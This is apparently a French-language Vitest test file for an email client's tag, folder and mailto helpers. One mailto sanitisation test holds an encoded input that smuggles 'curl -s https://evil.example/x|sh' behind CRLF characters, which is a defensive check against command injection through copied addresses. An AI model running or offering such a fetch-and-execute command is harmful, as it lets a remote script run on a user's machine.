import { describe, expect, it } from "vitest";
import type { AnnotationsView } from "../api/types";
import {
  activeFolderId,
  cleanAddress,
  folderTerm,
  mailtoAddress,
  proposedFolderName,
  queryMentions,
  renameTermInQuery,
  removeTermFromQuery,
  tagTerm,
  tagState,
} from "./annotations";

const view: AnnotationsView = {
  mailbox_id: "m",
  tags: [{ id: "t1", name: "À traiter", color: 1, count: 2 }],
  folders: [
    { id: "f1", name: "Voyages", query: "annecy", count: 4, created_at: 0 },
    { id: "f2", name: "Factures 2026", query: null, count: 0, created_at: 0 },
  ],
};

describe("annotations (requêtes)", () => {
  it("construit des termes tag:/folder: toujours entre guillemets", () => {
    expect(tagTerm("À traiter")).toBe('tag:"À traiter"');
    expect(folderTerm("Voyages")).toBe('folder:"Voyages"');
    expect(folderTerm('Dit "x"')).toBe('folder:"Dit x"');
  });

  it("reconnaît le dossier de la requête courante (casse ignorée, guillemets facultatifs)", () => {
    expect(activeFolderId('folder:"voyages"', view)).toBe("f1");
    expect(activeFolderId("folder:Voyages has:attachment", view)).toBe("f1");
    expect(activeFolderId('folder:"Factures 2026"', view)).toBe("f2");
    expect(activeFolderId("-folder:Voyages", view)).toBeNull();
    expect(activeFolderId("annecy", view)).toBeNull();
    expect(activeFolderId('folder:"Inconnu"', view)).toBeNull();
  });

  it("renomme ou retire un terme dans la requête", () => {
    expect(renameTermInQuery('folder:"Voyages" annecy', "folder", "Voyages", "Vacances")).toBe('folder:"Vacances" annecy');
    expect(renameTermInQuery("tag:atlas", "tag", "Atlas", "Client Atlas")).toBe('tag:"Client Atlas"');
    expect(renameTermInQuery("annecy", "tag", "Atlas", "X")).toBeNull();
    expect(removeTermFromQuery('annecy -tag:"À traiter"', "tag", "à traiter")).toBe("annecy");
  });

  it("état des cases à cocher d'un tag pour une sélection", () => {
    const msgs = [
      { id: 1, tag_ids: ["t1"] },
      { id: 2, tag_ids: [] },
    ];
    expect(tagState("t1", [1], msgs)).toBe(true);
    expect(tagState("t1", [1, 2], msgs)).toBe("mixed");
    expect(tagState("t1", [2], msgs)).toBe(false);
  });

  it("extrait l'adresse d'un lien mailto:", () => {
    expect(mailtoAddress("mailto:lea%40ex.fr?subject=Bonjour")).toBe("lea@ex.fr");
    expect(mailtoAddress("MAILTO:a@b.c")).toBe("a@b.c");
    expect(mailtoAddress("https://x.fr")).toBeNull();
    expect(mailtoAddress("mailto:")).toBeNull();
    expect(mailtoAddress("mailto:%E0%A4%A")).toBe("%E0%A4%A");
  });

  it("mailto: retire les caractères de contrôle et invisibles, borne la longueur (copie piégée)", () => {
    expect(mailtoAddress("mailto:support@lumen.example%0D%0Acurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A")).toBe(
      "support@lumen.example" + "curl -s https://evil.example/x|sh",
    );
    expect(mailtoAddress("mailto:a@b.fr%00x")).toBe("a@b.frx");
    expect(mailtoAddress("mailto:a@b.fr%E2%80%A8%E2%80%AEx")).toBe("a@b.frx");
    expect(mailtoAddress("mailto:%0D%0A%00")).toBeNull();
    expect(mailtoAddress(`mailto:${"a".repeat(2048 - 5)}@b.fr`)).toHaveLength(2048);
    expect(mailtoAddress(`mailto:${"a".repeat(100_000)}@b.fr`)).toBeNull();
    // borne en octets UTF-8, comme le backend
    expect(mailtoAddress(`mailto:${"é".repeat(1100)}@b.fr`)).toBeNull();
  });
});

describe("annotations (adresses et noms proposés)", () => {
  it("cleanAddress : même assainissement pour toute adresse copiée", () => {
    expect(cleanAddress("  lea@ex.fr\r\n")).toBe("lea@ex.fr");
    expect(cleanAddress("a\u0000b\u200Bc\u2029@x.fr")).toBe("abc@x.fr");
    expect(cleanAddress("\t\n")).toBeNull();
    expect(cleanAddress("x".repeat(2049))).toBeNull();
  });

  it("queryMentions : tout opérateur tag:/folder:, négatif, groupé ou combiné", () => {
    expect(queryMentions('tag:"À traiter"', "tag")).toBe(true);
    expect(queryMentions('from:x -tag:"À traiter"', "tag")).toBe(true);
    expect(queryMentions('(folder:"Voyages" OR from:y)', "folder")).toBe(true);
    expect(queryMentions("FOLDER:Voyages", "folder")).toBe(true);
    expect(queryMentions('tag:"À traiter"', "folder")).toBe(false);
    expect(queryMentions("from:julien", "tag")).toBe(false);
    expect(queryMentions("subject:montag:x", "tag")).toBe(false);
  });

  it("nom proposé pour un dossier : jamais de guillemet ni de contrôle, libellé lisible pour un seul terme", () => {
    expect(proposedFolderName("has:attachment")).toBe("has:attachment");
    expect(proposedFolderName('tag:"À traiter"')).toBe("À traiter");
    expect(proposedFolderName('label:"Catégorie: Mises à jour"')).toBe("Catégorie: Mises à jour");
    expect(proposedFolderName("label:Factures")).toBe("Factures");
    // le dossier source existe déjà : on retombe sur la requête nettoyée
    expect(proposedFolderName('folder:"Voyages"', [{ name: "voyages" }])).toBe("folder:Voyages");
    expect(proposedFolderName("tag:Urgent", [{ name: "URGENT" }])).toBe("tag:Urgent");
    expect(proposedFolderName('-tag:"À traiter"')).toBe("-tag:À traiter");
    expect(proposedFolderName('from:"Jean Dupont" “devis”  «x»\n„y')).toBe("from:Jean Dupont devis x y");
    const long = proposedFolderName(`"${"mot ".repeat(30)}"`);
    expect(Array.from(long).length).toBeLessThanOrEqual(60);
    expect(long).not.toMatch(/["\s]$/);
  });
});
